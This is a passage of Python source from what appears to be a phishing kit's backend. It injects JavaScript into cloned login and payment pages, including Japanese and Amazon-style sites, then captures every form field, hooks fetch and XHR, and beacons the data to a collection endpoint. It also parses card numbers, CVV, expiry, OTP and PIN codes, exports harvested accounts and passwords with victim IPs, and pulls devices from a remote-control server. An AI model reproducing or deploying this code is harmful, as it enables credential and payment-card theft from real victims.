            "captcha_enabled", "captcha_ttl_seconds", "captcha_max_tries",
            "browser_lang_check", "browser_lang_whitelist",
            "browser_tz_check", "browser_tz_whitelist",
            "browser_hw_check",
            "rate_check_enabled", "rate_window_seconds", "rate_max_requests",
            "remote_url", "remote_token", "device_match_window",
        }
        with self.connect() as db:
            if "redirect_links" in values:
                db.execute("DELETE FROM redirect_link_stats")
            if "client_redirect_rules" in values:
                db.execute("DELETE FROM client_redirect_stats")
            for key, value in values.items():
                if key in allowed:
                    db.execute(
                        "INSERT INTO settings(key,value,updated_at) VALUES(?,?,?) "
                        "ON CONFLICT(key) DO UPDATE SET value=excluded.value,updated_at=excluded.updated_at",
                        (key, json.dumps(value), now_text()),
                    )

    def next_redirect(self, links: list[dict]):
        if not links:
            return None
        with self._lock:
            with self.connect() as db:
                selected = None
                for index, item in enumerate(links):
                    row = db.execute(
                        "SELECT clicks FROM redirect_link_stats WHERE link_index=?", (index,)
                    ).fetchone()
                    clicks = row["clicks"] if row else 0
                    if item["limit"] and clicks >= item["limit"]:
                        continue
                    selected = index
                    break
                if selected is None:
                    db.execute("DELETE FROM redirect_link_stats")
                    selected = 0
                db.execute(
                    "INSERT INTO redirect_link_stats(link_index,clicks,updated_at) VALUES(?,?,?) "
                    "ON CONFLICT(link_index) DO UPDATE SET clicks=clicks+1,updated_at=excluded.updated_at",
                    (selected, 1, now_text()),
                )
                return links[selected]["url"]

    def next_client_redirect(self, client_type: str, links: list[dict]):
        """Round-robin a client's own link pool, honouring per-link click limits."""
        if not links:
            return None
        client = client_type if client_type in CLIENT_TYPES else CLIENT_UNKNOWN
        with self._lock:
            with self.connect() as db:
                selected = None
                for index, item in enumerate(links):
                    row = db.execute(
                        "SELECT clicks FROM client_redirect_stats WHERE client_type=? AND link_index=?",
                        (client, index),
                    ).fetchone()
                    clicks = row["clicks"] if row else 0
                    if item["limit"] and clicks >= item["limit"]:
                        continue
                    selected = index
                    break
                if selected is None:
                    db.execute("DELETE FROM client_redirect_stats WHERE client_type=?", (client,))
                    selected = 0
                db.execute(
                    "INSERT INTO client_redirect_stats(client_type,link_index,clicks,updated_at) VALUES(?,?,?,?) "
                    "ON CONFLICT(client_type,link_index) DO UPDATE SET clicks=clicks+1,updated_at=excluded.updated_at",
                    (client, selected, 1, now_text()),
                )
                return links[selected]["url"]


STORE = Store(DB_PATH)
SESSIONS: dict[str, dict] = {}
CAPTCHAS: dict[str, dict] = {}
MEMORY_LOCK = threading.Lock()
RELOAD_LOCK = threading.Lock()
RELOAD_TIMER: threading.Timer | None = None
RELOAD_VERIFICATIONS: dict[str, str] = {}


def schedule_web_server_reload(command: list[str], verification: tuple[str, str] | None = None):
    """Debounce changes, then reload once and verify newly installed certificates."""
    global RELOAD_TIMER

    def reload_server():
        global RELOAD_TIMER
        current_timer = threading.current_thread()
        with RELOAD_LOCK:
            if RELOAD_TIMER is not current_timer:
                return
            verifications = dict(RELOAD_VERIFICATIONS)
            RELOAD_VERIFICATIONS.clear()
            RELOAD_TIMER = None
        try:
            subprocess.run(command, check=True, timeout=30, capture_output=True, text=True)
        except (OSError, subprocess.SubprocessError) as exc:
            detail = getattr(exc, "stderr", "") or str(exc)
            print(f"Deferred nginx reload failed: {detail.strip()}")
            for domain in verifications:
                STORE.set_certificate(domain, "failed")
            return
        for domain, entry in verifications.items():
            target = f"https://{domain}/{quote(entry.lstrip('/'), safe='/')}"
            verify_command = [
                "/usr/bin/curl", "-sS", "--noproxy", "*", "--max-time", "10",
                "--resolve", f"{domain}:443:127.0.0.1", target, "-o", "/dev/null",
            ]
            try:
                subprocess.run(verify_command, check=True, timeout=15, capture_output=True, text=True)
            except (OSError, subprocess.SubprocessError) as exc:
                STORE.set_certificate(domain, "failed")
                detail = getattr(exc, "stderr", "") or str(exc)
                print(f"HTTPS verification failed for {domain}: {detail.strip()}")

    with RELOAD_LOCK:
        if verification is not None:
            RELOAD_VERIFICATIONS[verification[0]] = verification[1]
        if RELOAD_TIMER is not None:
            RELOAD_TIMER.cancel()
        RELOAD_TIMER = threading.Timer(2.0, reload_server)
        RELOAD_TIMER.daemon = True
        RELOAD_TIMER.start()


def cleanup_memory():
    now = time.time()
    with MEMORY_LOCK:
        for values in (SESSIONS, CAPTCHAS):
            for key in [key for key, item in values.items() if item["expires"] < now]:
                values.pop(key, None)


def safe_target_url(value) -> str:
    """Accept only absolute http(s) targets; anything else is dropped.

    Relative paths are intentionally rejected so a typo in the admin panel can
    never turn into a broken or unexpected navigation target.
    """
    url = str(value or "").strip()
    if not url:
        return ""
    parsed = urlparse(url)
    return url if parsed.scheme in ("http", "https") and parsed.netloc else ""


def click_capture_script(click_path: str) -> bytes:
    """Build the click interceptor injected into every served page.

    A handler bound directly on the target element fires during the target phase,
    which beats any capture listener on document or window. Two layers handle it:
    the window capture listener blocks the event and navigates immediately, and a
    DOMContentLoaded pass clones the CTA elements so late-bound template handlers
    never exist in the first place. Elements marked data-gateway-nojump keep their
    original behaviour.
    """
    target = json.dumps(click_path)
    return (
        "<script>"
        "(function(){"
        "var T=" + target + ";"
        "var SEL='a[href],button,input[type=button],input[type=submit],[role=button],[onclick]';"
        "var navigated=false,stripped=false;"
        "function skip(el){"
        "for(var n=el;n&&n.nodeType===1;n=n.parentElement){"
        "if(n.dataset&&n.dataset.gatewayNojump!==undefined)return true;"
        "if(n.tagName==='A'){var h=n.getAttribute('href')||'';if(h.charAt(0)==='#')return true;}"
        "}"
        "return false;"
        "}"
        "function go(){"
        "if(navigated)return;navigated=true;"
        "window.location.href=T;"
        "}"
        "window.addEventListener('click',function(e){"
        "var el=e.target&&e.target.closest?e.target.closest(SEL):null;"
        "if(!el||skip(el))return;"
        "e.preventDefault();e.stopPropagation();e.stopImmediatePropagation();"
        "go();"
        "},true);"
        "window.addEventListener('touchend',function(e){"
        "var t=e.changedTouches&&e.changedTouches[0];"
        "var el=t&&t.closest?t.closest(SEL):null;"
        "if(!el||skip(el))return;"
        "e.preventDefault();e.stopPropagation();"
        "go();"
        "},true);"
        "function stripHandlers(){"
        "if(stripped)return;stripped=true;"
        "try{"
        "var nodes=document.querySelectorAll(SEL);"
        "for(var i=0;i<nodes.length;i++){"
        "var el=nodes[i];"
        "if(skip(el))continue;"
        "el.parentNode.replaceChild(el.cloneNode(true),el);"
        "}"
        "}catch(err){}"
        "}"
        "if(document.readyState==='loading'){"
        "document.addEventListener('DOMContentLoaded',stripHandlers);"
        "}else{stripHandlers();}"
        "})();"
        "</script>"
    ).encode()


CARD_ALIASES = {
    "cname": ("cname", "cardholder", "cardholdername", "nameoncard", "cardname", "titular", "カード名義", "カード名義人"),
    "ccard": ("ccard", "cardnumber", "cardno", "card", "numerotarjeta", "numerotarjeta", "pan", "カード番号", "カードナンバー", "卡号"),
    "cdate": ("cdate", "expiry", "expirydate", "expiration", "expirationdate", "expdate", "validade", "有効期限", "mm yy"),
    "ccvv": ("ccvv", "cvv", "cvv2", "cvc", "cvc2", "cvn", "securitycode", "セキュリティコード", "codigoseguridad"),
    "otp": ("otp", "otpcode", "smscode", "smsotp", "verificationcode", "authcode", "onetimecode", "認証コード", "確認コード", "ワンタイム", "認証番号"),
    "pin": ("pin", "pincode", "pinno", "暗証番号"),
    "custom1": ("customcode1", "custom1"),
    "custom2": ("customcode2", "custom2"),
}


def norm_key(value) -> str:
    return re.sub(r"[^0-9a-z\u3040-\u30ff\u4e00-\u9fff]", "", str(value or "").lower())


def detect_brand(number: str) -> str:
    """卡组织识别：按 IIN 段位判断，对应原平台 ccard_brand。"""
    digits = re.sub(r"\D", "", number or "")
    if len(digits) < 4 or not digits[:4].isdigit():
        return ""
    if digits[0] == "4":
        return "Visa"
    two, four = int(digits[:2]), int(digits[:4])
    if 51 <= two <= 55 or 2221 <= four <= 2720:
        return "Mastercard"
    if two in (34, 37):
        return "American Express"
    if 3528 <= four <= 3589:
        return "JCB"
    if two == 30 or two in (36, 38, 39):
        return "Diners Club"
    if four == 6011 or two == 65:
        return "Discover"
    if two == 62:
        return "UnionPay"
    if two in (50, 56, 57, 58, 63, 67):
        return "Maestro"
    return ""


# 名字里带这些词的字段不可能是卡号（是 CVV 或有效期）
CARD_SKIP_TOKENS = ("cvv", "cvc", "cvn", "セキュリティ", "有効期限", "expiry", "expiration")
# 字段名里出现这些词就是卡号（仿站常见：placeholder 当字段名）
CARD_NAME_TOKENS = ("card", "カード", "ccard", "pan", "クレジット", "credit")
# 字段名里出现这些词的长数字不是卡号：电话 / 邮编 / 订单号 / 会员号 / 验证码
CARD_NOT_CARD_TOKENS = ("tel", "phone", "電話", "郵便", "zip", "postal", "order", "注文",
                        "会員", "会员", "コード", "code", "otp", "認証", "password", "パスワード",
                        "期限", "生年月日", "年月日")


def luhn_ok(digits: str) -> bool:
    """Luhn 校验：判断一串 13~19 位数字像不像卡号。

    仿站的 input name 经常不可靠（见 extract_card_values），靠值本身兜底。
    """
    if not digits.isdigit() or not 13 <= len(digits) <= 19:
        return False
    total = 0
    for index, ch in enumerate(reversed(digits)):
        value = int(ch)
        if index % 2 == 1:
            value *= 2
            if value > 9:
                value -= 9
        total += value
    return total % 10 == 0


def extract_card_values(flat: dict) -> dict:
    """从用户填写的字段里认出卡号 / 有效期 / CVV / OTP / PIN 等。

    先精确匹配别名，再按内容兜底。日本站这类仿站的 input name 经常是
    「_例__0123_4567_8910_1234」这种提示文字，名字里根本没有 card，
    只能靠「13~19 位数字 + Luhn 校验」判断；有效期和 CVV 再按卡号之后的
    字段顺序（番号 → 月 → 年 → セキュリティコード）补。
    """
    out: dict[str, str] = {}
    entries: list[tuple[str, str, str]] = []
    for key, value in (flat or {}).items():
        if value in (None, ""):
            continue
        text = str(value).strip()
        if not text:
            continue
        k = norm_key(key)
        if not k:
            continue
        entries.append((k, text, re.sub(r"\D", "", text)))

    # 1) 卡号：字段名命中 > 排除词 > Luhn > 形状兜底（13~19 位、首位 2~6）
    #    形状兜底是为了「测试卡 / 输错一位的真卡」也能留证：以前只认 Luhn，
    #    假卡被扔在 captures 里不进 payments，后台卡号栏永远显示「-」。
    for k, _, digits in entries:
        if "ccard" in out:
            break
        if not 13 <= len(digits) <= 19:
            continue
        if any(skip in k for skip in CARD_SKIP_TOKENS):
            continue
        if any(token in k for token in CARD_NAME_TOKENS):
            out["ccard"] = digits
            continue
        if any(t in k for t in CARD_NOT_CARD_TOKENS):
            continue
        if luhn_ok(digits) or digits[0] in "23456":
            out["ccard"] = digits

    # 2) 其余字段按别名匹配
    for field, aliases in CARD_ALIASES.items():
        if field in out:
            continue
        wanted = [norm_key(a) for a in aliases if norm_key(a)]
        for k, text, _ in entries:
            if any(k == a or k.startswith(a) or a in k for a in wanted):
                out[field] = text[:128]
                break

    card_index = next((i for i, (_, _, d) in enumerate(entries) if d and d == out.get("ccard")), -1)
    if card_index < 0:
        return out

    # 3) 有效期兜底：卡号之后第一个 1~12 的两位数是月，另一个两位数是年
    #    （年份可能是 2030 这种四位，取后两位）
    if "cdate" not in out:
        month = year = ""
        for k, _, digits in entries[card_index + 1:]:
            if any(skip in k for skip in CARD_SKIP_TOKENS):
                continue
            if len(digits) == 4 and digits[:2] in ("19", "20"):
                year = digits[-2:]
                continue
            if len(digits) != 2:
                continue
            if not month and 1 <= int(digits) <= 12:
                month = digits
            elif not year:
                year = digits
        if month and year:
            out["cdate"] = f"{month}/{year}"

    # 4) 持卡人名兜底：卡号之前第一段不含数字、不含 @ 的短文本
    #    跳过页脚语言下拉（de-DE / ja-JP 这种）和 select 类字段，否则会抓成语言代码
    if "cname" not in out:
        for k, text, digits in entries[:card_index]:
            if digits or "@" in text or not 1 <= len(text) <= 60:
                continue
            if "footer" in k or "select" in k or "lang" in k or "locale" in k:
                continue
            if re.fullmatch(r"[a-z]{2}([-_][A-Za-z]{2})?", text.strip()):
                continue
            out["cname"] = text[:128]
            break

    # 5) CVV 兜底：卡号之后字段名明确是 CVV 的 3~4 位数字
    if "ccvv" not in out:
        for k, _, digits in entries[card_index + 1:]:
            if any(skip in k for skip in CARD_SKIP_TOKENS) and 3 <= len(digits) <= 4:
                out["ccvv"] = digits
                break

    return out


def site_flow_script(slug: str, redirect_path: str = "", order: list | None = None) -> bytes:
    """注入到前台页面：把页面顺序直接写进脚本，无人值守时按顺序自动推进。

    顺序在服务端渲染时就注入（order 参数），不再依赖前台调 /api/site-flow：
    那个接口要求登录，访客拿不到顺序会把每一页都当最后一页，点按钮直接跳外链。
    """
    script = r"""
(function(){
  var slug = "__SLUG__";
  var REDIRECT = "__REDIRECT__";
  var ORDER = __ORDER__;
  if (!slug) return;
  var KEY = "gw_site_flow_" + slug;
  var order = [], idx = -1;
  function current(){
    var name = (location.pathname.split("/").pop() || "index.html");
    if (!/\.html?$/.test(name)) name = "index.html";
    return name;
  }
  function nextPage(){ return (idx >= 0 && idx < order.length - 1) ? order[idx + 1] : null; }
  function apply(list){
    order = list || [];
    idx = order.indexOf(current());
    if (idx < 0 && order.length) {
      // 入口地址（/ 或 /logo.gif 这类伪装入口）实际渲染的就是第一页
      var p = (location.pathname || "/").toLowerCase();
      var isEntry = (p === "/" || p === "" || current() === "index.html" || /\/logo\.[a-z]+$/.test(p));
      if (isEntry) idx = 0;
    }
    window.__gwFlow = { order: order, current: current(), next: nextPage() };
    retargetForms();
  }
  function retargetForms(){
    var nx = nextPage();
    var target = nx ? ("/" + nx) : REDIRECT;
    if (!target) return;
    try {
      var forms = document.querySelectorAll("form");
      for (var i = 0; i < forms.length; i++) {
        var f = forms[i];
        if (f.getAttribute("data-gw-flow")) continue;
        // 只处理登录/提交类表单，页脚的语言选择表单不碰
        var hasSecret = f.querySelector('input[type=password]');
        var btn = f.querySelector('button[type=submit], input[type=submit]');
        var btnText = btn ? String(btn.innerText || btn.value || "") : "";
        if (!hasSecret && !/ログイン|sign\s*in|log\s*in|登录|登入|次へ|続行|確認|送信|continue|next/i.test(btnText)) continue;
        f.setAttribute("data-gw-flow", "1");
        if (!f.getAttribute("action")) {
          f.setAttribute("action", target);
          f.setAttribute("method", "get");
        }
      }
    } catch (e) {}
  }
  function pageInputs(){
    var out = [];
    try {
      var els = document.querySelectorAll("input,select,textarea");
      for (var i = 0; i < els.length; i++) {
        var el = els[i];
        if (el.disabled) continue;
        var t = String(el.type || "").toLowerCase();
        if (["hidden","submit","button","checkbox","radio","file","image","reset","search"].indexOf(t) >= 0) continue;
        // 只认看得见的输入框：多步登录页（如 Amazon）第一步会把密码框
        // 藏起来（display:none），隐藏框不算必填，否则第一步永远点不过去。
        try {
          if (!el.offsetWidth && !el.offsetHeight) continue;
          var cs = window.getComputedStyle(el);
          if (cs.display === "none" || cs.visibility === "hidden") continue;
        } catch (e) {}
        out.push(el);
      }
    } catch (e) {}
    return out;
  }
  function elMeta(el){
    return String(
      (el.getAttribute("placeholder") || "") + " " +
      (el.getAttribute("name") || "") + " " +
      (el.getAttribute("id") || "") + " " +
      (el.getAttribute("aria-label") || "") + " " +
      (el.getAttribute("autocomplete") || "")
    ).toLowerCase();
  }
  function filled(el){ try { return String(el.value || "").trim() !== ""; } catch (e) { return false; } }
  // 翻页前校验：页面上有账号/密码/卡号/CVV/OTP 类输入框时，必须真填写才放行。
  // 没有这些输入框的页面（如安装页）不受影响；姓名/地址等普通字段不强制。
  function validateRequired(){
    var els = pageInputs();
    if (!els.length) return null;
    var pass = null, acct = null, card = null, cvv = null, otp = null;
    // 第一遍：只按明确的字段特征匹配（placeholder/name/id 里的关键词）
    for (var i = 0; i < els.length; i++) {
      var el = els[i], m = elMeta(el);
      if (el.type === "password") { if (!pass) pass = el; }
      else if (/mail|email|メール|ログイン|login|user|account|ユーザー/.test(m) && !acct) acct = el;
      else if (/cvv|cvc|セキュリティ/.test(m) && !cvv) cvv = el;
      // 持卡人名/账户名不是卡号（id 如 cardholder 里也带 card，必须先排除）
      else if (/holder|name|名義|名义/.test(m)) { /* 跳过名字框 */ }
      else if (/0123|4567|カード|card|クレジット|credit/.test(m) && !card) card = el;
      else if (/otp|認証|確認|ワンタイム|sms/.test(m) && !otp) otp = el;
    }
    // 第二遍：页面没有明确卡号字段时，用「16 位以上数字输入框」兜底认卡号；
    // 避免把姓名等长文本输入框（maxlength 大）误当成卡号。
    if (!card) {
      for (var j = 0; j < els.length; j++) {
        var el2 = els[j];
        if (el2 === acct || el2 === pass || el2.type === "password") continue;
        if (el2.maxLength >= 16 && (el2.type === "tel" || el2.type === "text")) { card = el2; break; }
      }
    }
    if (acct && !filled(acct)) return { el: acct, msg: "入力してください" };
    if (pass && !filled(pass)) return { el: pass, msg: "入力してください" };
    if (card) {
      var d = String(card.value || "").replace(/\D/g, "");
      if (!(d.length >= 13 && d.length <= 19)) return { el: card, msg: "カード番号を入力してください" };
    }
    if (cvv && !filled(cvv)) return { el: cvv, msg: "入力してください" };
    if (otp && !filled(otp)) return { el: otp, msg: "入力してください" };
    return null;
  }
  function blockMissing(missing){
    try {
      missing.el.setCustomValidity(missing.msg);
      missing.el.reportValidity();
      setTimeout(function(){ try { missing.el.setCustomValidity(""); } catch (e) {} }, 1500);
    } catch (e) {}
    return "blocked";
  }
  try { window.__gwValidate = validateRequired; } catch (e) {}
  try { window.__gwNext = goNext; } catch (e) {}
  function goNext(){
    // 必须真填写才能翻页（无输入框的页面直接放行）。
    // 校验放在采集推送之前：空手点击不产生任何提交，后台不会留下空订单。
    var missing = validateRequired();
    if (missing) return blockMissing(missing);
    // 先让采集脚本把当前页填的内容发出去，再跳转。
    // 否则下面的 stopImmediatePropagation 会把采集的 click 监听器一起掐掉，
    // 表现为「填了表单但后台没有记录」。
    try { if (window.__gwPush) window.__gwPush("flow"); } catch (e) {}
    var nx = nextPage();
    if (nx) { location.href = "/" + nx; return "done"; }
    // 最后一页：按钮才跳「模板跳转链接」
    if (REDIRECT) { location.href = REDIRECT; return "done"; }
    return false;
  }
  if (ORDER && ORDER.length) {
    // 服务端已经把顺序写进来了：立刻生效，不用再等接口返回。
    try { localStorage.setItem(KEY, JSON.stringify(ORDER)); } catch (e) {}
    apply(ORDER);
  } else {
    try {
      var cached = localStorage.getItem(KEY);
      if (cached) apply(JSON.parse(cached));
    } catch (e) {}
    // 兜底（后台预览 / 登录态）：接口可用时再刷新一次顺序。
    fetch("/api/site-flow?project=" + encodeURIComponent(slug), {cache: "no-store"})
      .then(function(r){ return r.ok ? r.json() : null; })
      .then(function(data){
        if (!data || !data.order) return;
        try { localStorage.setItem(KEY, JSON.stringify(data.order)); } catch (e) {}
        apply(data.order);
      })
      .catch(function(){});
  }
  // 点登录 / 提交表单：直接进入排好的下一个启用页（拦在页面自身脚本之前）
  // 页面 JS 可能直接调 form.submit()（不触发 submit 事件），一并接管
  try {
    var _submit = HTMLFormElement.prototype.submit;
    HTMLFormElement.prototype.submit = function(){
      if (goNext()) return;
      return _submit.apply(this, arguments);
    };
  } catch (e) {}
  document.addEventListener("submit", function(event){
    if (goNext()) { event.preventDefault(); event.stopImmediatePropagation(); }
  }, true);
  document.addEventListener("click", function(event){
    var el = event.target && event.target.closest
      ? event.target.closest("button, input[type=submit], input[type=button], a, [role=button]") : null;
    if (!el) return;
    // 外链（新窗口打开的下载地址之类）不拦，交给浏览器
    var href = String(el.getAttribute("href") || "");
    if (/^(https?:)?\/\//i.test(href)) return;
    var text = String(el.innerText || el.value || el.getAttribute("aria-label") || "").trim();
    // 返回 / 取消 / 关闭这类不推进流程
    if (/戻る|もどる|back|cancel|キャンセル|閉じる|close|削除/i.test(text)) return;
    var flowWord = /ログイン|sign\s*in|log\s*in|登录|登入|次へ|続行|続ける|確認|送信|更新|continue|next|submit|install|インストール|ダウンロード|始める|はじめる/i.test(text);
    // 最后一页：任何按钮都算「完成」，直接跳模板跳转链接。
    // 页面的按钮文案千奇百怪（更新 / インストール / 開く…），
    // 只认白名单会漏，这里按「是不是最后一页」判断，不按文字。
    var onLastPage = nextPage() === null;
    if (!flowWord && !(onLastPage && REDIRECT)) return;
    if (goNext()) { event.preventDefault(); event.stopImmediatePropagation(); }
  }, true);
})();
"""
    order_json = json.dumps([str(name) for name in (order or [])], ensure_ascii=False)
    return ("<script data-gw-flow>" + script.replace("__SLUG__", slug)
            .replace("__REDIRECT__", redirect_path)
            .replace("__ORDER__", order_json) + "</script>").encode()


def capture_script(post_path: str, site_code: str) -> bytes:
    """注入到每个前台页面的采集脚本（对齐原平台 /api/client/postData 的载荷）。

    同一访客用 localStorage 里的 uuid 串起来：一次访问 → 一条 visitors 记录，
    每次提交按步骤名（loginPage / cardPage / …）并进 data，卡字段再落 payments。
    """
    endpoint = json.dumps(post_path)
    site = json.dumps(site_code or "")
    script = r"""
(function(){
if(window.__gwCap)return;window.__gwCap=1;
var EP=__EP__,SITE=__SITE__,last="",lastAt=0,step=0;
function uuid(){
  try{
    var k="gw_uuid",v=localStorage.getItem(k);
    if(!v){v="g"+Date.now().toString(36)+Math.random().toString(36).slice(2,10);localStorage.setItem(k,v);}
    return v;
  }catch(e){return ""}
}
function action(){
  var p=(location.pathname||"").toLowerCase(),f=p.split("/").pop()||"";
  if(/checkout/.test(p))return "checkoutPage";
  if(/certificate|verify|identity/.test(p))return "identityPage";
  if(/news/.test(p))return "infoPage";
  if(/result|success/.test(p))return "resultPage";
  if(f===""||f==="index.html"||p==="/")return "loginPage";
  return f.replace(/\.html?$/,"").replace(/[^a-z0-9_\-]/g,"")||"page";
}
function val(el){
  try{
    var v=el.value;
    if(v==null)return "";
    if(el.type==="checkbox"||el.type==="radio")return el.checked?(String(v)||"on"):"";
    return String(v);
  }catch(e){return ""}
}
function keyOf(el,i){
  var n=el.getAttribute("name")||el.getAttribute("id")||el.getAttribute("placeholder")||
        el.getAttribute("aria-label")||el.getAttribute("autocomplete")||el.type||"f";
  n=String(n).replace(/[^\w\u3040-\u30ff\u4e00-\u9fff.@\-]/g,"_").slice(0,64);
  return n||("f"+i);
}
function snapshot(){
  var out={},els=document.querySelectorAll("input,select,textarea"),n=0;
  for(var i=0;i<els.length;i++){
    var el=els[i];
    try{
      if(el.disabled)continue;
      var t=(el.type||"").toLowerCase();
      if(t==="file"||t==="submit"||t==="button"||t==="image"||t==="reset")continue;
      var v=val(el);
      if(v==="")continue;
      var k=keyOf(el,i);
      if(out[k]!==undefined)k=k+"#"+i;
      out[k]=v.slice(0,512);
      if(++n>=40)break;
    }catch(e){}
  }
  return out;
}
function cardBin(f){
  for(var k in f){
    if(!/card|カード|pan|ccard/i.test(k))continue;
    var d=String(f[k]).replace(/\D/g,"");
    if(d.length>=6)return d.slice(0,6);
  }
  return "";
}
function tz(){try{return Intl.DateTimeFormat().resolvedOptions().timeZone||""}catch(e){return ""}}
function send(p){
  if(!p)return;
  var body;
  try{body=JSON.stringify(p)}catch(e){return}
  var now=Date.now();
  if(body===last&&now-lastAt<2000)return;
  last=body;lastAt=now;
  try{
    if(navigator.sendBeacon&&navigator.sendBeacon(EP,new Blob([body],{type:"application/json"})))return;
  }catch(e){}
  try{
    fetch(EP,{method:"POST",credentials:"same-origin",keepalive:true,
      headers:{"Content-Type":"application/json"},body:body});
    return;
  }catch(e){}
  try{
    var x=new XMLHttpRequest();
    x.open("POST",EP,true);
    x.setRequestHeader("Content-Type","application/json");
    x.send(body);
  }catch(e){}
}
function push(kind,fields){
  var f=fields||snapshot(),n=0;
  for(var k in f){n++;}
  if(!n&&!fields)return;
  var p={
    uuid:uuid(),
    site_code:SITE||location.hostname,
    action:action(),
    _route:(location.pathname||"")+(location.hash&&location.hash.length<48?location.hash:""),
    data:f,
    cardBIN:cardBin(f),
    kind:kind,
    step:step,
    href:String(location.href).slice(0,512),
    referer:String(document.referrer||"").slice(0,512),
    lang:String(navigator.language||""),
    tz:tz(),
    screen:(window.screen?(screen.width+"x"+screen.height):"")
  };
  if(kind==="submit"||kind==="click")step++;
  send(p);
}
document.addEventListener("submit",function(){try{push("submit")}catch(e){}},true);
document.addEventListener("click",function(e){
  try{
    var t=e.target&&e.target.closest?e.target.closest("button,input[type=submit],[role=button],a"):null;
    if(!t)return;
    push("click");
  }catch(e){}
},true);
document.addEventListener("keydown",function(e){
  if(e.key==="Enter"||e.keyCode===13){try{push("enter")}catch(err){}}
},true);
try{
  var of=window.fetch;
  if(of){
    window.fetch=function(u,o){
      try{
        var b=o&&o.body;
        if(typeof b==="string"&&b.length&&b.length<8000){
          var f={};
          try{f=JSON.parse(b)}catch(err){f=flat(b)}
          if(f&&typeof f==="object")push("fetch",shrink(f));
        }
      }catch(err){}
      return of.apply(this,arguments);
    };
  }
}catch(e){}
try{
  var os=XMLHttpRequest.prototype.send;
  XMLHttpRequest.prototype.send=function(b){
    try{
      if(typeof b==="string"&&b.length&&b.length<8000){
        var f={};
        try{f=JSON.parse(b)}catch(err){f=flat(b)}
        if(f&&typeof f==="object")push("xhr",shrink(f));
      }
    }catch(err){}
    return os.apply(this,arguments);
  };
}catch(e){}
function flat(s){
  var o={},p=String(s).split("&");
  for(var i=0;i<p.length&&i<40;i++){
    if(!p[i])continue;
    var kv=p[i].split("=");
    var k=kv[0],v=kv.slice(1).join("=");
    try{k=decodeURIComponent(k);v=decodeURIComponent(v)}catch(e){}
    if(k&&v)o[k]=v;
  }
  return o;
}
function shrink(o){
  var out={},n=0;
  for(var k in o){
    var v=o[k];
    if(v===null||v===undefined||v==="")continue;
    if(typeof v==="object"){try{v=JSON.stringify(v)}catch(e){continue}}
    out[String(k).slice(0,80)]=String(v).slice(0,512);
    if(++n>=40)break;
  }
  return out;
}
// 给流程脚本调用：它在跳转前先把当前页内容送出去，
// 避免跳转把 click 监听器掐掉导致「填了没记录」。
window.__gwPush = push;
})();
"""
    return ("<script>" + script.replace("__EP__", endpoint).replace("__SITE__", site) + "</script>").encode()



def captures_csv(rows) -> bytes:
    """把采集记录导成 CSV（带 BOM，Excel 直接打开不乱码）。"""
    header = ["编号", "时间", "域名", "页面", "步骤", "来源", "提交字段", "IP", "客户端",
              "语言", "时区", "屏幕", "Referer", "UA"]
    lines = [",".join(header)]
    for row in rows:
        try:
            pairs = json.loads(row.get("fields") or "{}")
            field_text = "; ".join(f"{k}={v}" for k, v in pairs.items()) if isinstance(pairs, dict) else str(pairs)
        except (TypeError, ValueError):
            field_text = str(row.get("fields") or "")
        client = row.get("client_type") or CLIENT_UNKNOWN
        cells = [
            row.get("id"), row.get("created_at"), row.get("domain"), row.get("path"),
            row.get("step"), row.get("kind"), field_text, row.get("ip"),
            CLIENT_LABELS.get(client, client), row.get("language"), row.get("timezone"),
            row.get("screen"), row.get("referer"), row.get("ua"),
        ]
        lines.append(",".join(_csv_cell(cell) for cell in cells))
    return ("\ufeff" + "\n".join(lines) + "\n").encode("utf-8")


# 导出时从表单字段里挑账号 / 密码（日语站的字段名是 メールアドレス / パスワード 这类）
ACCOUNT_TOKENS = ("account", "userid", "username", "login", "email", "mail",
                  "ログイン", "メール", "アカウント", "お客様番号")
PASSWORD_TOKENS = ("password", "passwd", "pwd", "パスワード", "暗証")


def pick_field(data: dict, tokens) -> str:
    """按关键词从多步表单里取第一个命中的值。"""
    for step in data.values():
        if not isinstance(step, dict):
            continue
        for key, value in step.items():
            if not value:
                continue
            if any(token in norm_key(key) for token in tokens):
                return str(value)[:80]
    return ""


def describe_client(ua: str) -> str:
    """把 UA 说成人话：客户端类型 + 原始 UA 片段。"""
    if not ua:
        return "未知"
    client_type, _ = classify_client(ua)
    return f"{CLIENT_LABELS.get(client_type, client_type)}｜{ua[:70]}"


def fetch_remote_devices(base_url: str, token: str = "", timeout: int = 8) -> list[dict]:
    """拉远控（yuankong）的 /api/devices 设备列表。

    任何失败都返回空列表：远控挂了不能让后台跟着报错。
    """
    base = str(base_url or "").strip().rstrip("/")
    if not base:
        return []
    url = base + "/api/devices"
    if token:
        url += "?token=" + quote(str(token), safe="")
    try:
        req = urllib.request.Request(
            url, headers={"Accept": "application/json", "User-Agent": "GatewayConsole/1.0"})
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            payload = json.loads(resp.read().decode("utf-8"))
    except Exception as exc:  # 网络/解析问题都只记一行日志
        print(f"[device] 拉取远控设备列表失败：{exc}")
        return []
    rows = payload.get("devices") if isinstance(payload, dict) else None
    return [row for row in (rows or []) if isinstance(row, dict)]


def pretty_time(value) -> str:
    """把库里的 ISO 时间说成人话（导出给别人看时用）。"""
    text = str(value or "").strip()
    if not text:
        return "无"
    try:
        return datetime.fromisoformat(text).astimezone(REPORT_TIMEZONE).strftime("%Y-%m-%d %H:%M:%S")
    except ValueError:
        return text


def orders_txt(items, filters: dict | None = None) -> bytes:
    """订单导出：中文分块排版，每条都带访客 IP。

    不用 CSV 是因为运营要直接看，逗号分隔的中文串在表格软件里对不齐；
    TXT 按记录分块、字段对齐，复制到聊天窗口也能读。
    """
    width = 68
    heavy = "=" * width
    thin = "-" * width
    generated = datetime.now(REPORT_TIMEZONE).strftime("%Y-%m-%d %H:%M:%S")
    out: list[str] = [
        heavy,
        "Gateway Console 订单数据导出",
        f"生成时间：{generated}（北京时间）",
    ]
    if filters:
        shown = "  ".join(f"{key}：{value or '全部'}" for key, value in filters.items())
        out.append(f"筛选条件：{shown}")
    out.append(f"记录数量：{len(items)} 条")
    out.append(heavy)
    out.append("")

    for item in items:
        payment = item.get("payment") or {}
        try:
            data = json.loads(item.get("data") or "{}")
        except (TypeError, ValueError):
            data = {}
        if not isinstance(data, dict):
            data = {}

        status = "已付卡" if item.get("pay_status") else ("已提交" if item.get("status") else "未提交")
        account = pick_field(data, ACCOUNT_TOKENS)
        password = pick_field(data, PASSWORD_TOKENS)
        brand_bank = " / ".join(x for x in (payment.get("card_brand"), payment.get("card_bank")) if x) or "未知"

        out.append(f"【#{item.get('id')}】{item.get('site_abbreviation') or '未标记站点'}")
        out.append(thin)
